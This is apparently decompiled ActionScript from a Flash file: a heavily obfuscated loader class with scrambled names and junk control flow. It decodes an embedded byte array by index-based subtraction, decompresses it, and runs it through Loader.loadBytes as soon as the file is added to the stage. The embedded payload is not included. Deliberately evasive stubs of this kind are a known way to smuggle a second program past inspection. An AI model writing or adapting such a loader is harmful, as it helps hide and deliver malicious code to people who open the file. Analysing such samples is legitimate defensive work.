package
{
   import flash.display.Loader;
   import flash.display.Sprite;
   import flash.events.Event;
   import flash.system.LoaderContext;
   import flash.utils.ByteArray;
   
   public class Main extends Sprite
   {
      
      private var §each §:Class;
      
      public function Main()
      {
         var _loc1_:Boolean = true;
         var _loc2_:Boolean = false;
         if(_loc1_)
         {
            this.§each § = §_-B§;
            while(true)
            {
               if(_loc1_ || Boolean(this))
               {
                  super();
                  if(_loc2_ && _loc2_)
                  {
                     break;
                  }
               }
               if(stage)
               {
                  if(_loc1_)
                  {
                     break;
                  }
               }
               else
               {
                  addEventListener(Event.ADDED_TO_STAGE,this.§_-l§);
               }
            }
            this.§_-l§();
            if(_loc1_)
            {
            }
         }
      }
      
      private function §_-l§(param1:Event = null) : void
      {
         var _loc2_:Boolean = false;
         var _loc3_:Boolean = true;
         while(true)
         {
            if(_loc3_)
            {
               removeEventListener(Event.ADDED_TO_STAGE,this.§_-l§);
               if(!(_loc3_ || _loc2_))
               {
                  break;
               }
            }
            this.§_-0r§();
            break;
         }
      }
      
      private function §_-0r§() : void
      {
         var _loc5_:Boolean = true;
         var _loc6_:Boolean = false;
         var _loc1_:ByteArray = new this.§each §() as ByteArray;
         var _loc2_:int = 0;
         while(true)
         {
            if(_loc2_ >= _loc1_.length)
            {
               if(!(_loc6_ && Boolean(this)))
               {
                  break;
               }
               §§goto(addr0078);
            }
            _loc1_[_loc2_] -= _loc2_ % _loc1_.length;
            if(_loc5_ || Boolean(_loc3_))
            {
               _loc2_++;
               if(!(_loc5_ || Boolean(_loc1_)))
               {
                  break;
               }
            }
         }
         _loc1_.uncompress();
         addr0078:
         var _loc3_:Loader = new Loader();
         var _loc4_:LoaderContext = new LoaderContext();
         _loc4_.checkPolicyFile = false;
         if(_loc5_ || Boolean(this))
         {
            _loc4_.applicationDomain = null;
            while(true)
            {
               if(!(_loc6_ && Boolean(_loc2_)))
               {
                  _loc4_.securityDomain = null;
                  if(!_loc5_)
                  {
                     break;
                  }
                  _loc3_.loadBytes(_loc1_,_loc4_);
                  if(!_loc5_)
                  {
                     break;
                  }
               }
               addChild(_loc3_);
               break;
            }
         }
      }
   }
}

